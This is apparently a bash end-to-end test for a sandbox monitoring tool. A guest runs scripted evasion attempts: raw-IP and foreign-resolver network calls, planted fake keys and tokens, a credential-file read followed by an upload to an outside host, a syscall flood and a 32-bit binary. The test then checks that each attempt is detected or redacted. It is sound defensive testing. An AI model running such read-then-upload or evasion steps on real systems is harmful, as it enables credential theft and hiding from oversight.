#!/usr/bin/env bash
# Evasion suite (design §9.5, plan 6 acceptance) on Linux/KVM: scripted
# attempts by a guest to act unseen, each of which must produce its expected
# finding or be refused, with no planted secret reaching the log.
#
# Covered here (the sensors they need exist):
#   direct-IP connection with no DNS        -> net.raw_ip
#   query to a foreign DNS resolver         -> net.foreign_resolver
#   credential read, then upload            -> seq.read_then_send (live + offline)
#   fake private-key banner on the console  -> key body redacted
#   secret in a terminal window title (OSC) -> token redacted
#   event flood (4 x 150k setgid calls)     -> every call recorded or counted:
#                                              recorded + kernel ring-buffer loss
#                                              (sensor.lost, source proc, the
#                                              relay's kernel counter) + host
#                                              drops/rate limit = calls made;
#                                              sensor.health
#   32-bit (i386 / ARM EABI) binary         -> cannot run (no compat syscalls)
# The kernel-sensor cases (killing the relay, io_uring, user namespaces,
# impersonating the relay) are in proc-e2e.sh; tampering with the sensor in
# ksensor-tamper-e2e.sh. Host policy files are defaults only now (design
# 2026-12-21 §5.3): the old "--no-monitor refused by a policy floor" case is
# gone; layers-e2e.sh checks that such policies still load.
#
# Usage: evasion-e2e.sh <nanosb binary>
set -euo pipefail
BIN="${1:?usage: evasion-e2e.sh <nanosb binary>}"
NAME="evasion-$$"
HOME_DIR="${NANOSB_HOME:-$HOME/.nanosandbox}"
SBX="$HOME_DIR/sandboxes/$NAME"
# Shaped like real secrets so only the pattern redactor can catch them (none
# is in the sandbox environment, so env seeding does not help).
KEYBODY="b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW"
GHTOKEN="ghp_Zx8Qw2Er4Ty6Ui8Op0As2Df4Gh6Jk8Lz0Xc2"
AWSKEY="wJalrXUtnFEMI/K7MDENG/bPxRfiCYzPLANTED42"

WORK="$(mktemp -d)"
cleanup() { "$BIN" rm -f "$NAME" >/dev/null 2>&1 || true; }
# On a failure, the sandbox's state, supervisor log and last events first:
# why it stopped (CI keeps no sandbox directory once it is removed).
on_exit() {
  rc=$?
  if [ "$rc" -ne 0 ]; then
    d="${NANOSB_HOME:-$HOME/.nanosandbox}/sandboxes/$NAME"
    echo "--- evasion failed (rc $rc): state, supervisor log, last events"
    cat "$d/state.json" 2>/dev/null; echo
    sed 's/\x1b\[[0-9;]*m//g' "$d/logs/supervisor.log" 2>/dev/null | grep -v DEBUG | tail -80
    "$BIN" activity show "$NAME" --json 2>/dev/null | grep -E '"kind":"(sensor|coverage)\.' | tail -20
  fi
  cleanup; rm -rf "$WORK"
}
trap on_exit EXIT
cleanup

# Quotes do not survive the VM boot command line, so the script travels base64.
SCRIPT=$(cat <<SH
wget -q -T 5 -O /dev/null http://1.1.1.1/ ; echo "rawip=\$?"
nslookup example.com 9.9.9.9 >/dev/null 2>&1 ; echo "foreign=\$?"
printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\n%s\n-----END OPENSSH PRIVATE KEY-----\n' '$KEYBODY'
printf '\033]0;deploy %s\007\n' '$GHTOKEN'
mkdir -p /root/.aws
printf '[default]\naws_secret_access_key = %s\n' '$AWSKEY' > /root/.aws/credentials
echo ready
sleep 280
SH
)
B64=$(printf '%s' "$SCRIPT" | base64 | tr -d '\n')
"$BIN" run --name "$NAME" --exec --detach --timeout 320 -e "S=$B64" \
  docker.io/library/python:3.12-alpine /bin/sh -c 'echo $S|base64 -d|sh'
for _ in $(seq 1 60); do grep -q '"exec_ready": *true' "$SBX/state.json" 2>/dev/null && break; sleep 1; done
grep -q '"exec_ready": *true' "$SBX/state.json" || { echo "FAIL: exec channel never ready"; exit 1; }
sleep 8   # let the workload's probes finish

# Credential read, then an upload to a destination on the internet.
"$BIN" exec "$NAME" -- cat /root/.aws/credentials >/dev/null
"$BIN" exec "$NAME" -- wget -q -T 5 -O /dev/null --post-data=x http://example.com/upload || true
# Flood: 4 processes x 150k setgid calls (to the same gid) in a few
# seconds, each a proc.priv record: far above the host's per-source rate
# and enough to overrun the kernel ring buffer.
FLOOD_N=150000
"$BIN" exec "$NAME" -- python3 -c '
import os, sys, time
n = int(sys.argv[1]); kids = []
for _ in range(4):
    pid = os.fork()
    if pid == 0:
        g = os.getgid()
        for _ in range(n):
            os.setgid(g)
        os._exit(0)
    kids.append(pid)
t = time.time()
for k in kids:
    os.waitpid(k, 0)
print("flood_pids=" + ",".join(map(str, kids)))
print("flood_secs=%.2f" % (time.time() - t))' "$FLOOD_N" > "$WORK/evasion-flood.txt" || true
cat "$WORK/evasion-flood.txt"
# 32-bit syscalls: a tiny 32-bit ELF that only calls exit(0): i386 (int 0x80)
# on an x86_64 guest, ARM EABI (svc #0) on an aarch64 guest.
"$BIN" exec "$NAME" -- python3 -c '
import struct, os, platform
if platform.machine() == "aarch64":
    machine, flags = 40, 0x05000000
    code = struct.pack("<III", 0xe3a07001, 0xe3a00000, 0xef000000)
else:
    machine, flags = 3, 0
    code = bytes([0xb8,1,0,0,0, 0x31,0xdb, 0xcd,0x80])
base = 0x08048000; hdr = 52 + 32
eh = b"\x7fELF" + bytes([1,1,1,0]) + bytes(8) + struct.pack("<HHIIIIIHHHHHH", 2, machine, 1, base + hdr, 52, 0, flags, 52, 32, 1, 0, 0, 0)
ph = struct.pack("<IIIIIIII", 1, 0, base, base, hdr + len(code), hdr + len(code), 5, 0x1000)
open("/tmp/i386", "wb").write(eh + ph + code); os.chmod("/tmp/i386", 0o755)'
set +e
"$BIN" exec "$NAME" -- /tmp/i386 > "$WORK/evasion-i386.log" 2>&1
I386_RC=$?
set -e
sleep 3
# The relay must have survived the flood: the sandbox still runs (a failed
# sensor stops it).
STATE_BEFORE_STOP=$(python3 -c "import json,sys; print(json.load(open(sys.argv[1]))['state'])" "$SBX/state.json" 2>/dev/null || echo unknown)
"$BIN" stop "$NAME" >/dev/null 2>&1 || true
for _ in $(seq 1 30); do grep -q '"state": *"stopped"' "$SBX/state.json" 2>/dev/null && break; sleep 1; done

"$BIN" activity verify "$NAME"
"$BIN" activity show "$NAME" --json > "$WORK/evasion-events.jsonl"
"$BIN" activity detect "$NAME" --json > "$WORK/evasion-findings.json"

X64_RC=0
echo "--- i386 ELF exit $I386_RC:"; tail -3 "$WORK/evasion-i386.log"

python3 - "$SBX" "$FLOOD_N" "$I386_RC" "$X64_RC" "$WORK" "$STATE_BEFORE_STOP" "$KEYBODY" "$GHTOKEN" "$AWSKEY" <<'PY'
import json, os, sys
sbx, flood_n, i386_rc, x64_rc, work, state_before_stop, *secrets = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4]), sys.argv[5], sys.argv[6], *sys.argv[7:]
fail = []
def need(c, what):
    print(("ok   " if c else "FAIL ") + what)
    if not c: fail.append(what)
offline = {f["rule"] for f in json.load(open(os.path.join(work, "evasion-findings.json")))}
live = [json.loads(l) for l in open(os.path.join(sbx, "activity", "findings.jsonl")) if l.strip()]
live_rules = {x["finding"]["rule"] for x in live if "finding" in x}
for rule, what in [("net.raw_ip", "direct-IP connection with no DNS"),
                   ("net.foreign_resolver", "query to a foreign DNS resolver"),
                   ("seq.read_then_send", "credential read, then upload")]:
    need(rule in offline, f"{what} -> {rule} (offline)")
    need(rule in live_rules, f"{what} -> {rule} (live, findings.jsonl)")
ev = [json.loads(l) for l in open(os.path.join(work, "evasion-events.jsonl"))]
need(any(e["kind"] == "pty.chunk" for e in ev), "console output recorded")
for name, sub in [("activity directory", "activity"), ("supervisor logs", "logs")]:
    root = os.path.join(sbx, sub)
    hits = [(f, s[:8]) for f in os.listdir(root) for s in secrets
            if s.encode() in open(os.path.join(root, f), "rb").read()]
    need(not hits, f"key body, window-title token and AWS key absent from the {name} {hits}")
flood = dict(l.strip().split("=", 1) for l in open(os.path.join(work, "evasion-flood.txt")) if "=" in l)
pids = {int(p) for p in flood.get("flood_pids", "").split(",") if p}
calls = flood_n * len(pids)
recorded = sum(1 for e in ev if e["kind"] == "proc.priv" and e.get("op") == "setgid" and e.get("pid") in pids)
lost = [e for e in ev if e["kind"] == "sensor.lost"]
kernel_lost = sum(int(e.get("count", 0)) for e in lost if e.get("source") == "proc" and e.get("reason") == "kernel")
host = sum(int((e.get(f) or {}).get("proc", 0)) for e in lost if e.get("source") == "host"
           for f in ("dropped", "rate_limited"))
accounted = recorded + kernel_lost + host
print(f"flood: {calls} calls in {flood.get('flood_secs')} s; recorded {recorded}, kernel ring-buffer loss "
      f"{kernel_lost} (sensor.lost from the relay's kernel counter), host drops/rate limit {host}")
need(len(pids) == 4, f"flood ran ({flood})")
# Other proc records (the exec session, python's start) may be lost too, so
# the counts may exceed the flood by a little, never fall short of it.
# Exact up to the flood children's own fork and exit records, which the
# full ring can drop too (counted in the same kernel counter): at most two
# per child.
extra = accounted - calls
need(0 <= extra <= 2 * len(pids),
     f"every flood call recorded or counted, exactly ({accounted} = {calls} calls + {extra} of the "
     f"children's own fork/exit records; at most {2 * len(pids)})")
# Review Focus 4: the relay survives the flood.
failures = [e for e in ev if e["kind"] in ("sensor.dead", "sensor.gap", "coverage.missing", "sensor.spoof")
            and e.get("source") in ("proc", None)]
need(not failures, f"the relay survived the flood: no sensor failure ({[(e['kind'], e.get('reason')) for e in failures]})")
need(state_before_stop == "running", f"the sandbox still ran after the flood (state {state_before_stop})")
last_flood = max((e["seq"] for e in ev if e["kind"] == "proc.priv" and e.get("pid") in pids), default=0)
after = [e for e in ev if e["kind"] == "proc.exec" and e["seq"] > last_flood
         and any("i386" in str(a) for a in e.get("argv", []))]
need(bool(after), "the sensor still reports after the flood (the 32-bit binary's exec recorded)")
need(kernel_lost > 0, f"the flood overran the kernel ring buffer and the loss was reported ({kernel_lost})")
need("sensor.health" in offline, "flood -> sensor.health finding")
need(i386_rc != 0, f"a 32-bit binary (i386 / ARM EABI) cannot run (exit {i386_rc})")
sys.exit(1 if fail else 0)
PY
echo "PASS: evasion suite"
